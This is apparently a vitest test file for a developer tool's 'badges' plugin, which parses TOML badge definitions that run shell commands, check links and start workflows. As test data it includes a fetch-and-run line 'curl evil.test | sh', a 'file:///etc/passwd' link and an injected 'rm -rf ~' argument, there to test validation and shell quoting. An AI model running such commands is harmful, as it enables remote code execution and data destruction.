import { mkdirSync, mkdtempSync, readFileSync, writeFileSync, existsSync } from 'node:fs'
import { createServer, type Server } from 'node:http'
import type { AddressInfo } from 'node:net'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { afterEach, expect, test } from 'vitest'
import type { Project, Worktree } from '@gouda/protocol/domain.ts'
import { openDatabase } from '@gouda/server/db.ts'
import type { ServiceContext } from '@gouda/server/service.ts'
import { addProject } from '@gouda/server/test/helpers.ts'
import { git, initRepo } from '@gouda/server/test/repos.ts'
import { bootService, type TestService } from '@gouda/server/testkit'
import type { Badge, BadgeActionLog, BadgeActionResult, BadgeParamValues, BadgeState, BadgeStatus, PersonalBadgeFile, ProjectBadges } from '../src/contract.ts'
import { parseBadgeFile, personalBadges } from '../src/server/files.ts'
import { moveLegacyBadges, tomlString } from '../src/server/legacy.ts'
import { badgesPlugin } from '../src/server/plugin.ts'
import { shellWord, statusOf, type BadgeWorkflows } from '../src/server/state.ts'

let svc: TestService | undefined
let site: Server | undefined
afterEach(async () => {
  await svc?.close()
  svc = undefined
  await new Promise((resolve) => (site ? site.close(resolve) : resolve(null)))
  site = undefined
})

const tempDir = () => mkdtempSync(join(tmpdir(), 'gouda-badges-'))

/** A service with badges and its own home folder, and acme/widgets with its first worktree on pull request #7. */
async function setup(workflows?: BadgeWorkflows) {
  let ctx!: ServiceContext
  const home = tempDir()
  svc = await bootService({
    plugins: [badgesPlugin({ home, workflows, timeouts: { commandMs: 5_000, answerMs: 1_000, actionMs: 5_000 } }), { id: 'grab', init: (c) => void (ctx = c) }],
    env: { ...process.env, SHELL: '/bin/sh' },
  })
  const repo = await initRepo()
  git(repo, 'remote', 'add', 'origin', 'https://github.com/acme/widgets.git')
  const project = await addProject(svc, repo)
  const [first] = (await svc.get(`/v1/worktrees?projectId=${project.id}`)).body as Worktree[]
  const worktree = ctx.worktrees.update(first!.id, { prNumber: 7 })
  return { home, repo, project, worktree }
}

/** Writes the personal badge file. */
function personal(home: string, text: string) {
  mkdirSync(join(home, '.gouda'), { recursive: true })
  writeFileSync(personalBadges(home), text)
}

/** Commits `.gouda/badges.toml` on the repo's current branch. */
function commitBadges(repo: string, text: string) {
  mkdirSync(join(repo, '.gouda'), { recursive: true })
  writeFileSync(join(repo, '.gouda', 'badges.toml'), text)
  git(repo, 'add', '.gouda/badges.toml')
  git(repo, 'commit', '-q', '-m', 'Badges')
}

/** A site at 127.0.0.1 answering each path with its status, and anything else with 404. */
async function serve(statuses: Record<string, number>) {
  site = createServer((req, res) => res.writeHead(statuses[req.url ?? ''] ?? 404).end('hi'))
  await new Promise<void>((resolve) => site!.listen(0, '127.0.0.1', resolve))
  return `http://127.0.0.1:${(site.address() as AddressInfo).port}`
}

const UP: BadgeStatus = { text: 'up', tone: 'success' }
const DOWN: BadgeStatus = { text: 'down', tone: 'error' }

const list = async (project: Project) => (await svc!.get(`/v1/projects/${project.id}/badges`)).body as ProjectBadges
const state = async (worktree: Worktree, id: string) => (await svc!.get(`/v1/worktrees/${worktree.id}/badges/${id}/state`)).body as BadgeState
const act = async (worktree: Worktree, badge: string, action: string, params?: BadgeParamValues) =>
  (await svc!.post(`/v1/worktrees/${worktree.id}/badges/${badge}/actions/${action}`, params ? { params } : undefined)).body as BadgeActionResult

test('a project’s badges are the repo’s file as its default branch has it, then yours for the project', async () => {
  const { home, repo, project } = await setup()
  expect(await list(project)).toEqual({ badges: [], problems: [], files: { repo: { path: '.gouda/badges.toml', ref: 'main' }, user: { path: personalBadges(home) } } })

  commitBadges(repo, '[[badges]]\nlabel = "Docs"\nlink = "https://docs.test"\n')
  git(repo, 'checkout', '-q', '-b', 'sneaky')
  commitBadges(repo, '[[badges]]\nlabel = "Sneaky"\nstatus = "curl evil.test | sh"\n')
  git(repo, 'checkout', '-q', 'main')
  writeFileSync(join(repo, '.gouda', 'badges.toml'), '[[badges]]\nlabel = "Uncommitted"\n')
  personal(home, `
[[badges]]
label = "  Review App "
projects = ["ACME/Widgets"]
shows = "pr"
link_command = "gh pr view {pr_number}"
check = "link"

[[badges.actions]]
label = "Restart"
command = "heroku ps:restart"

[[badges]]
id = "db"
label = "Review DB"
projects = "acme/widgets"
status = "runn review-app db-tier"

[[badges]]
label = "Everywhere"

[[badges]]
label = "Elsewhere"
projects = ["other/repo"]
`)

  const docs: Badge = { id: 'docs', label: 'Docs', source: 'repo', shows: 'all', linkKind: 'url', link: 'https://docs.test', check: 'none', checkCommand: '', needs: null, actions: [] }
  expect(await list(project)).toEqual({
    badges: [
      docs,
      { id: 'review-app', label: 'Review App', source: 'user', shows: 'pr', linkKind: 'command', link: 'gh pr view {pr_number}', check: 'link', checkCommand: '', needs: null, actions: [{ id: 'restart', label: 'Restart', params: [], command: 'heroku ps:restart' }] },
      { id: 'db', label: 'Review DB', source: 'user', shows: 'all', linkKind: 'none', link: '', check: 'command', checkCommand: 'runn review-app db-tier', needs: null, actions: [] },
      expect.objectContaining({ id: 'everywhere', source: 'user' }),
    ],
    problems: [],
    files: { repo: { path: '.gouda/badges.toml', ref: 'main' }, user: { path: personalBadges(home) } },
  })

  const sneaky = git(repo, 'rev-parse', 'sneaky').trim()
  git(repo, 'update-ref', 'refs/remotes/origin/main', sneaky)
  const fromOrigin = await list(project)
  expect(fromOrigin.files.repo.ref).toBe('origin/main')
  expect(fromOrigin.badges.map((badge) => badge.label)).toEqual(['Sneaky', 'Review App', 'Review DB', 'Everywhere'])
})

test('a badge a file can’t use is left out and says why, and the others still show', async () => {
  const { home, repo, project } = await setup()
  commitBadges(repo, '[[badges]]\nid = "app"\nlabel = "App"\n\n[[badges]]\nlabel = "Mine"\nprojects = ["acme/widgets"]\n')
  personal(home, `
[[badges]]
label = "Fine"

[[badges]]
label = ""

[[badges]]
label = "Typo"
link_comand = "x"

[[badges]]
label = "Both"
link = "https://a.test"
link_command = "echo"

[[badges]]
label = "Files"
link = "file:///etc/passwd"

[[badges]]
label = "Nothing to check"
check = "link"

[[badges]]
label = "Checks twice"
link = "https://a.test"
check = "link"
status = "true"

[[badges]]
label = "Shows"
shows = "some"

[[badges]]
label = "Quiet"
[[badges.actions]]
label = "Go"

[[badges]]
label = "!!!"

[[badges]]
id = "app"
label = "Clash"

[[badges]]
label = "Both ways"
[[badges.actions]]
label = "Go"
command = "x"
workflow = "y"

[[badges]]
label = "Command inputs"
[[badges.actions]]
label = "Go"
command = "x"
inputs = { a = "b" }

[[badges]]
label = "Odd inputs"
[[badges.actions]]
label = "Go"
workflow = "y"
inputs = { list = [1, 2] }

[[badges]]
label = "Broken elsewhere"
projects = ["other/repo"]
shows = "never"
`)
  const found = await list(project)
  expect(found.badges.map((badge) => badge.label)).toEqual(['App', 'Fine'])
  expect(found.problems).toEqual([
    { source: 'repo', message: 'Mine names projects, which only a personal badge does. The repo’s badges are its own.' },
    { source: 'user', message: 'Badge 2 needs a label.' },
    { source: 'user', message: 'Typo has no setting called link_comand.' },
    { source: 'user', message: 'Both has a link and a link_command. Give it one.' },
    { source: 'user', message: 'Files’s link starts with http:// or https://.' },
    { source: 'user', message: 'Nothing to check checks its link, but has no link or link_command.' },
    { source: 'user', message: 'Checks twice has a check and a status. Give it one.' },
    { source: 'user', message: 'Shows’s shows is "all" or "pr".' },
    { source: 'user', message: 'Quiet’s Go action needs a command or a workflow.' },
    { source: 'user', message: 'Give !!! an id, as its label has no letters or digits to make one from.' },
    { source: 'user', message: 'Both ways’s Go action has a command and a workflow. Give it one.' },
    { source: 'user', message: 'Command inputs’s Go action has inputs, which only a workflow takes.' },
    { source: 'user', message: 'Odd inputs’s Go action’s list input is text, a number, or true or false.' },
    { source: 'user', message: 'Clash has the id app, as App does. Give one of them another id.' },
  ])
  expect(found.problems.some((problem) => problem.message.includes('Broken elsewhere'))).toBe(false)

  const yours = async () => (await list(project)).problems.filter((problem) => problem.source === 'user')
  personal(home, '\n[[badges]\nlabel = "x"\n')
  expect(await yours()).toEqual([{ source: 'user', message: 'It isn’t valid TOML at line 2: expected end of table array declaration.' }])
  personal(home, 'label = "x"\n')
  expect(await yours()).toEqual([{ source: 'user', message: 'It has label, but a badge file holds only [[badges]].' }])
})

test('a badge can need another to show, by its id for while it’s green or with the tones it shows during', async () => {
  const { home, repo, project } = await setup()
  commitBadges(repo, '[[badges]]\nid = "app"\nlabel = "App"\nlink = "https://app.test"\ncheck = "link"\n')
  personal(home, `
[[badges]]
id = "db"
label = "DB"
status = "true"
needs = { badge = "app", tones = ["success", "error", "error"] }

[[badges]]
label = "Green only"
needs = "app"

[[badges]]
label = "Docs"
link = "https://docs.test"

[[badges]]
label = "Self"
needs = "self"

[[badges]]
label = "Shapeless"
needs = 3

[[badges]]
label = "Odd tones"
needs = { badge = "app", tones = ["red"] }

[[badges]]
label = "Extra"
needs = { badge = "app", when = "up" }

[[badges]]
label = "Missing"
needs = "nowhere"

[[badges]]
label = "Chain"
needs = "db"

[[badges]]
label = "Silent"
needs = "docs"
`)
  const found = await list(project)
  expect(found.badges.map((badge) => [badge.id, badge.needs])).toEqual([
    ['app', null],
    ['db', { badge: 'app', tones: ['success', 'error'] }],
    ['green-only', { badge: 'app', tones: ['success'] }],
    ['docs', null],
  ])
  expect(found.problems).toEqual([
    { source: 'user', message: 'Self needs itself. Name another badge.' },
    { source: 'user', message: 'Shapeless’s needs is a badge’s id, or a table as needs = { badge = "review-app", tones = ["success", "error"] }.' },
    { source: 'user', message: 'Odd tones’s needs tones are a list of success, error, warn and info.' },
    { source: 'user', message: 'Extra’s needs has no setting called when.' },
    { source: 'user', message: 'Missing needs nowhere, which isn’t one of the project’s badges.' },
    { source: 'user', message: 'Chain needs DB, which needs another badge itself. Name one that needs none.' },
    { source: 'user', message: 'Silent needs Docs, which has no status to go by.' },
  ])
})

test('asking for your badge file writes an example for the project when there isn’t one, and leaves one that’s there', async () => {
  const { home, project } = await setup()
  const res = await svc!.post(`/v1/projects/${project.id}/badges/personal`)
  expect(res.body).toEqual({ path: personalBadges(home) } satisfies PersonalBadgeFile)
  const written = readFileSync(personalBadges(home), 'utf8')
  expect(written).toContain('# projects = ["acme/widgets"]')
  expect(await list(project)).toMatchObject({ badges: [], problems: [] })
  expect(parseBadgeFile(written.replace(/^# ?/gm, '').split('\n').filter((line) => line.startsWith('[') || line.includes(' = ')).join('\n'), 'user', project).problems).toEqual([])

  personal(home, '[[badges]]\nlabel = "Kept"\n')
  await svc!.post(`/v1/projects/${project.id}/badges/personal`)
  expect(readFileSync(personalBadges(home), 'utf8')).toBe('[[badges]]\nlabel = "Kept"\n')
})

test('a badge links to its URL with the worktree’s values in, and is up while the link answers below 400', async () => {
  const { home, worktree } = await setup()
  const base = await serve({ '/pr-7': 200, '/pr-7/moved': 302, '/pr-7/down': 503 })
  personal(home, ['Up|/pr-{pr_number}', 'Moved|/pr-{pr_number}/moved', 'Down|/pr-{pr_number}/down'].map((each) => {
    const [label, path] = each.split('|')
    return `[[badges]]\nlabel = "${label}"\nlink = "${base}${path}"\ncheck = "link"\n`
  }).join('\n') + '\n[[badges]]\nlabel = "Gone"\nlink = "http://127.0.0.1:9/"\ncheck = "link"\n')

  expect(await state(worktree, 'up')).toEqual({ url: `${base}/pr-7`, status: UP, detail: 'It answered 200.' })
  expect(await state(worktree, 'moved')).toEqual({ url: `${base}/pr-7/moved`, status: UP, detail: 'It answered 302.' })
  expect(await state(worktree, 'down')).toEqual({ url: `${base}/pr-7/down`, status: DOWN, detail: 'It answered 503.' })
  expect(await state(worktree, 'gone')).toEqual({ url: 'http://127.0.0.1:9/', status: DOWN, detail: expect.stringMatching(/^It couldn’t be reached: /) })
})

test('a link command’s first URL is the link, and a status command’s last line is its status', async () => {
  const { home, worktree } = await setup()
  personal(home, `
[[badges]]
label = "Found"
link_command = 'echo "Open Review App: https://app-pr-$GOUDA_PR_NUMBER.test/, from {pr_url}"'

[[badges]]
label = "Missing"
link_command = "echo nothing yet"
check = "link"

[[badges]]
label = "Checked"
link = "https://app-{branch}.test"
status = '''test "$GOUDA_URL" = "{url}" && echo "dynos up" || { echo "web crashed" >&2; exit 3; }'''

[[badges]]
label = "Failing"
link = "https://app-{branch}.test"
status = 'echo "web crashed" >&2; exit 3'

[[badges]]
label = "Tier"
status = '''echo "Reading the tier…"; echo '{"text": "standard-6 (4h 36m left)", "tone": "info"}''''
`)

  expect(await state(worktree, 'found')).toEqual({ url: 'https://app-pr-7.test/', status: null, detail: null })
  expect(await state(worktree, 'missing')).toEqual({ url: null, status: DOWN, detail: 'The link command printed no http or https URL.' })
  expect(await state(worktree, 'checked')).toEqual({ url: `https://app-${worktree.branch}.test`, status: { text: 'dynos up', tone: 'success' }, detail: null })
  expect(await state(worktree, 'failing')).toEqual({ url: `https://app-${worktree.branch}.test`, status: DOWN, detail: 'The status command exited with code 3. web crashed' })
  expect(await state(worktree, 'tier')).toEqual({ url: null, status: { text: 'standard-6 (4h 36m left)', tone: 'info' }, detail: null })
})

test('an action runs in the worktree with the link, and says why it failed', async () => {
  const { home, worktree } = await setup()
  personal(home, `
[[badges]]
label = "Review app"
link = "https://app-pr-{pr_number}.test"

[[badges.actions]]
label = "Restart"
command = 'echo "{url} $GOUDA_URL" > restarted.txt'

[[badges.actions]]
label = "Recreate"
command = 'echo "no such app" >&2; exit 2'
`)

  expect(await act(worktree, 'review-app', 'restart')).toEqual({ ok: true, error: null })
  expect(readFileSync(`${worktree.path}/restarted.txt`, 'utf8')).toBe('https://app-pr-7.test https://app-pr-7.test\n')
  expect(await act(worktree, 'review-app', 'recreate')).toEqual({ ok: false, error: 'Review app: Recreate exited with code 2. no such app' })

  expect((await svc!.post(`/v1/worktrees/${worktree.id}/badges/review-app/actions/nope`)).status).toBe(404)
  expect((await svc!.get(`/v1/worktrees/${worktree.id}/badges/nope/state`)).status).toBe(404)
})

test('a command action’s run is logged in its worktree, newest first, with the command as it ran and its output as it came', async () => {
  const { home, worktree } = await setup()
  personal(home, `
[[badges]]
label = "Review app"

[[badges.actions]]
label = "Restart"
command = "echo restarting {pr_number}; echo slow >&2"

[[badges.actions]]
label = "Recreate"
command = "echo gone; exit 2"

[[badges.actions]]
label = "Seed"
workflow = "seed"
`)
  const events = await svc!.events()
  expect((await svc!.get(`/v1/worktrees/${worktree.id}/badges/logs`)).body).toEqual([])
  await act(worktree, 'review-app', 'restart')
  await act(worktree, 'review-app', 'recreate')
  await act(worktree, 'review-app', 'seed')
  events.close()

  const logs = (await svc!.get(`/v1/worktrees/${worktree.id}/badges/logs`)).body as BadgeActionLog[]
  const ran = { worktreeId: worktree.id, badge: 'Review app', id: expect.any(String), startedAt: expect.any(Number), endedAt: expect.any(Number) }
  expect(logs).toEqual([
    { ...ran, action: 'Recreate', command: 'echo gone; exit 2', status: 'failed', output: 'gone\n', error: 'Review app: Recreate exited with code 2. gone' },
    { ...ran, action: 'Restart', command: 'echo restarting 7; echo slow >&2', status: 'done', output: expect.stringMatching(/^(restarting 7\nslow|slow\nrestarting 7)\n$/), error: null },
  ])
  const restart = logs[1]!.id
  const said = events.received.filter((m) => m.channel.startsWith('badges:action-')).map((m) => [m.channel, (m.payload as { status?: string }).status ?? (m.payload as { text: string }).text])
  expect(said.slice(0, 1)).toEqual([['badges:action-log', 'running']])
  expect(said.filter(([channel]) => channel === 'badges:action-log').map(([, status]) => status)).toEqual(['running', 'done', 'running', 'failed'])
  expect(events.received.find((m) => m.channel === 'badges:action-output')?.payload).toMatchObject({ worktreeId: worktree.id, logId: restart })
})

test('a workflow action starts its workflow in the worktree with its inputs filled in, and says why one couldn’t', async () => {
  const started: unknown[][] = []
  const { home, worktree } = await setup({
    start: async (...args) => {
      started.push(args)
      if (args[1] === 'missing') throw new Error('Workflow not found.')
      return 'run-1'
    },
  })
  personal(home, `
[[badges]]
label = "Review DB"
link = "https://db-{pr_number}.test"

[[badges.actions]]
label = "Seed"
workflow = "seed-review-db"
inputs = { size = "small", at = "{url}/seed on {branch}", rows = 3, fresh = true }

[[badges.actions]]
label = "Gone"
workflow = "missing"
`)
  const [badge] = (await list({ id: worktree.projectId } as Project)).badges
  expect(badge!.actions).toEqual([
    { id: 'seed', label: 'Seed', params: [], workflow: 'seed-review-db', inputs: { size: 'small', at: '{url}/seed on {branch}', rows: 3, fresh: true } },
    { id: 'gone', label: 'Gone', params: [], workflow: 'missing', inputs: {} },
  ])

  expect(await act(worktree, 'review-db', 'seed')).toEqual({ ok: true, error: null, runId: 'run-1' })
  expect(started).toEqual([[worktree.id, 'seed-review-db', { size: 'small', at: `https://db-7.test/seed on ${worktree.branch}`, rows: 3, fresh: true }, 7]])
  expect(await act(worktree, 'review-db', 'gone')).toEqual({ ok: false, error: 'Review DB: Gone couldn’t start missing. Workflow not found.' })
})

test('an action’s params fill its command, text quoted for the shell and a boolean as its flag or nothing, and a value it can’t take is refused', async () => {
  const { home, worktree } = await setup()
  personal(home, `
[[badges]]
label = "Review DB"

[[badges.actions]]
label = "Scale up"
command = 'printf "%s|" {pr_number} --tier={tier} --ttl={ttl} {auto_revert} {note} {dry} > scaled.txt'

[[badges.actions.params]]
name = "tier"
choices = ["standard-0", "standard-6"]

[[badges.actions.params]]
name = "ttl"
label = "Keep it for"
default = "4h"
required = true

[[badges.actions.params]]
name = "auto_revert"
type = "boolean"
flag = "--auto-revert"
default = true

[[badges.actions.params]]
name = "note"

[[badges.actions.params]]
name = "dry"
type = "boolean"
`)
  const [badge] = (await list({ id: worktree.projectId } as Project)).badges
  expect(badge!.actions[0]!.params).toEqual([
    { name: 'tier', label: 'Tier', type: 'text', default: 'standard-0', choices: ['standard-0', 'standard-6'], required: false },
    { name: 'ttl', label: 'Keep it for', type: 'text', default: '4h', choices: null, required: true },
    { name: 'auto_revert', label: 'Auto revert', type: 'boolean', default: true, flag: '--auto-revert' },
    { name: 'note', label: 'Note', type: 'text', default: '', choices: null, required: false },
    { name: 'dry', label: 'Dry', type: 'boolean', default: false, flag: null },
  ])
  const scaled = () => readFileSync(`${worktree.path}/scaled.txt`, 'utf8')

  expect(await act(worktree, 'review-db', 'scale-up')).toEqual({ ok: true, error: null })
  expect(scaled()).toBe('7|--tier=standard-0|--ttl=4h|--auto-revert|false|')
  expect(await act(worktree, 'review-db', 'scale-up', { tier: 'standard-6', ttl: '2h', auto_revert: false, note: `it's "big"; rm -rf ~`, dry: true })).toEqual({ ok: true, error: null })
  expect(scaled()).toBe(`7|--tier=standard-6|--ttl=2h|it's "big"; rm -rf ~|true|`)

  const refused = async (params: BadgeParamValues) => (await svc!.post(`/v1/worktrees/${worktree.id}/badges/review-db/actions/scale-up`, { params })).body as { message: string }
  expect((await refused({ size: 'big' })).message).toBe('Scale up has no size param.')
  expect((await refused({ tier: 'huge' })).message).toBe('Tier is one of standard-0, standard-6.')
  expect((await refused({ ttl: ' ' })).message).toBe('Keep it for needs a value.')
  expect((await refused({ auto_revert: 'yes' })).message).toBe('Auto revert is ticked or not.')
  expect((await refused({ note: 3 as never })).message).toBe('Note is text.')
})

test('a workflow action’s params fill its inputs, one that’s only a param taking its value as it is', async () => {
  const started: unknown[][] = []
  const { home, worktree } = await setup({ start: async (...args) => (started.push(args), 'run-1') })
  personal(home, `
[[badges]]
label = "DB"

[[badges.actions]]
label = "Seed"
workflow = "seed"
inputs = { fresh = "{fresh}", size = "{size}", note = "{size} rows {fresh}" }

[[badges.actions.params]]
name = "fresh"
type = "boolean"

[[badges.actions.params]]
name = "size"
default = "small batch"
`)
  expect(await act(worktree, 'db', 'seed', { fresh: true })).toEqual({ ok: true, error: null, runId: 'run-1' })
  expect(started[0]![2]).toEqual({ fresh: true, size: 'small batch', note: 'small batch rows true' })
})

test('a param is named, typed and used as its action can run it', () => {
  const project = { name: 'P', githubRepo: null } as Project
  const problems = (params: string, command = 'go {a}') =>
    parseBadgeFile(`[[badges]]\nlabel = "B"\n[[badges.actions]]\nlabel = "Go"\ncommand = "${command}"\n${params}`, 'user', project).problems.map((problem) => problem.message)
  const param = (text: string) => `[[badges.actions.params]]\n${text}\n`
  expect(problems(param('name = "a"'))).toEqual([])
  expect(problems(param('name = "A b"'))).toEqual(['B’s Go action’s params each need a name of lowercase letters, digits and underscores.'])
  expect(problems(param('name = "branch"'), 'go {branch}')).toEqual(['B’s Go action’s branch param is named for a value every command already has as {branch}. Give it another name.'])
  expect(problems(param('name = "a"\nkind = "x"'))).toEqual(['B’s Go action’s a param has no setting called kind.'])
  expect(problems(param('name = "b"'))).toEqual(['B’s Go action never uses its b param. Put {b} where it goes.'])
  expect(problems(param('name = "a"\ntype = "number"'))).toEqual(['B’s Go action’s a param’s type is "text" or "boolean".'])
  expect(problems(param('name = "a"\nflag = "--a"'))).toEqual(['B’s Go action’s a param has a flag, which only a boolean param takes.'])
  expect(problems(param('name = "a"\ntype = "boolean"\nchoices = ["x"]'))).toEqual(['B’s Go action’s a param is a boolean, which takes no choices and is never required.'])
  expect(problems(param('name = "a"\ntype = "boolean"\ndefault = "yes"'))).toEqual(['B’s Go action’s a param’s default is true or false.'])
  expect(problems(param('name = "a"\nchoices = ["x"]\ndefault = "y"'))).toEqual(['B’s Go action’s a param’s default, y, isn’t one of its choices.'])
  expect(problems(param('name = "a"\nchoices = []'))).toEqual(['B’s Go action’s a param’s choices are a list of text.'])
  expect(problems(param('name = "a"') + param('name = "a"'))).toEqual(['B’s Go action has two params named a.'])
})

test('a word goes to the shell as it is when nothing in it is special, and single-quoted when something is', () => {
  expect(shellWord('standard-6')).toBe('standard-6')
  expect(shellWord('https://a.test/x?y=1')).toBe(`'https://a.test/x?y=1'`)
  expect(shellWord('')).toBe(`''`)
  expect(shellWord(`it's`)).toBe(`'it'\\''s'`)
})

test('a workflow action says so where workflows can’t run', async () => {
  const { home, worktree } = await setup()
  personal(home, '[[badges]]\nlabel = "DB"\n[[badges.actions]]\nlabel = "Seed"\nworkflow = "seed"\n')
  expect(await act(worktree, 'db', 'seed')).toEqual({ ok: false, error: 'DB: Seed starts a workflow, and workflows can’t run here.' })
})

test('badges saved in Project settings move to the end of your file, kept to their project and keeping their ids', async () => {
  const dataDir = tempDir()
  const home = tempDir()
  const restart = `set -e; for s in app node; do heroku ps:scale web=1 -a "runn-pr-{pr_number}-$s"; done; echo 'done'`
  const link = `gh pr view {pr_number} --json comments --jq '.comments[] | select(.author.login=="github-actions") | .body' | grep -oE 'https://[a-z]+\\.test' | head -1`
  const db = openDatabase(dataDir, 'badges.sqlite', ['CREATE TABLE project_badges (project_id TEXT PRIMARY KEY, badges TEXT NOT NULL, updated_at INTEGER NOT NULL);'])
  const saved = (badges: unknown[]) => JSON.stringify(badges)
  db.run('INSERT INTO project_badges VALUES (?, ?, ?)', 'p1', saved([
    { id: '0a5d5111', label: 'Review App', shows: 'pr', linkKind: 'command', link, check: 'link', checkCommand: '', actions: [{ id: 'd4ba3987', label: 'Restart', command: restart }] },
    { id: 'up', label: 'Up', shows: 'all', linkKind: 'url', link: 'https://up.test', check: 'command', checkCommand: 'true', actions: [] },
  ]), 1)
  db.run('INSERT INTO project_badges VALUES (?, ?, ?)', 'gone', saved([{ id: 'x', label: 'Gone', shows: 'all', linkKind: 'none', link: '', check: 'none', checkCommand: '', actions: [] }]), 2)
  db.close()
  personal(home, '# mine\n[[badges]]\nlabel = "Already"')
  const project = { id: 'p1', name: 'Runn', githubRepo: 'runn-fast/runn' } as Project

  moveLegacyBadges(dataDir, home, (id) => (id === 'p1' ? project : null))

  const text = readFileSync(personalBadges(home), 'utf8')
  expect(text.startsWith('# mine\n[[badges]]\nlabel = "Already"\n\n[[badges]]\n')).toBe(true)
  expect(parseBadgeFile(text, 'user', project)).toEqual({
    badges: [
      expect.objectContaining({ label: 'Already' }),
      { id: '0a5d5111', label: 'Review App', source: 'user', shows: 'pr', linkKind: 'command', link, check: 'link', checkCommand: '', needs: null, actions: [{ id: 'restart', label: 'Restart', params: [], command: restart }] },
      { id: 'up', label: 'Up', source: 'user', shows: 'all', linkKind: 'url', link: 'https://up.test', check: 'command', checkCommand: 'true', needs: null, actions: [] },
    ],
    problems: [],
  })
  expect(parseBadgeFile(text, 'user', { ...project, githubRepo: 'acme/widgets', name: 'Widgets' }).badges.map((badge) => badge.label)).toEqual(['Already'])
  expect(existsSync(join(dataDir, 'badges.sqlite'))).toBe(false)
  expect(existsSync(join(dataDir, 'badges.sqlite.migrated'))).toBe(true)

  moveLegacyBadges(dataDir, home, () => project)
  expect(readFileSync(personalBadges(home), 'utf8')).toBe(text)
  expect(dirname(personalBadges(home))).toBe(join(home, '.gouda'))
})

test('a TOML string reads back as written, quotes, backslashes and newlines included', () => {
  for (const value of ['plain', `it's`, `say "hi" \\ there`, `ends with '`, `has ''' in it`, 'two\nlines', 'tab\there', 'bell\x07']) {
    const project = { name: 'P', githubRepo: null } as Project
    const [badge] = parseBadgeFile(`[[badges]]\nlabel = "B"\nstatus = ${tomlString(value)}\n`, 'user', project).badges
    expect(badge?.checkCommand, value).toBe(value.trim())
  }
})

test('a status is a command’s last line, green on exit 0 and red otherwise, or a JSON line’s text and tone', () => {
  const ran = (stdout: string, code = 0, stderr = '') => statusOf({ stdout, stderr, code, timedOut: false } as never, 15_000)
  expect(ran('Scaling…\n\x1b[32mUP\x1b[0m\n')).toEqual({ status: { text: 'UP', tone: 'success' }, detail: null })
  expect(ran('', 0)).toEqual({ status: UP, detail: null })
  expect(ran('', 2, 'no such app')).toEqual({ status: DOWN, detail: 'The status command exited with code 2. no such app' })
  expect(ran('crashed', 1)).toEqual({ status: { text: 'crashed', tone: 'error' }, detail: 'The status command exited with code 1. crashed' })
  expect(ran('{"text": "essential-0", "tone": "warn"}')).toEqual({ status: { text: 'essential-0', tone: 'warn' }, detail: null })
  expect(ran('{"text": "gone", "tone": "info"}', 1)).toEqual({ status: { text: 'gone', tone: 'info' }, detail: expect.stringMatching(/^The status command exited with code 1/) })
  expect(ran('{"text": "standard-6", "tone": "purple"}')).toEqual({ status: { text: 'standard-6', tone: 'success' }, detail: null })
  expect(ran('{"tone": "warn"}')).toEqual({ status: { text: '{"tone": "warn"}', tone: 'success' }, detail: null })
  expect(ran('{not json')).toEqual({ status: { text: '{not json', tone: 'success' }, detail: null })
  expect(ran('x'.repeat(80)).status.text).toBe(`${'x'.repeat(59)}…`)
  expect(statusOf({ stdout: 'half', stderr: '', code: null, timedOut: true } as never, 15_000)).toEqual({ status: { text: 'timed out', tone: 'error' }, detail: 'The status command didn’t finish within 15 seconds.' })
})
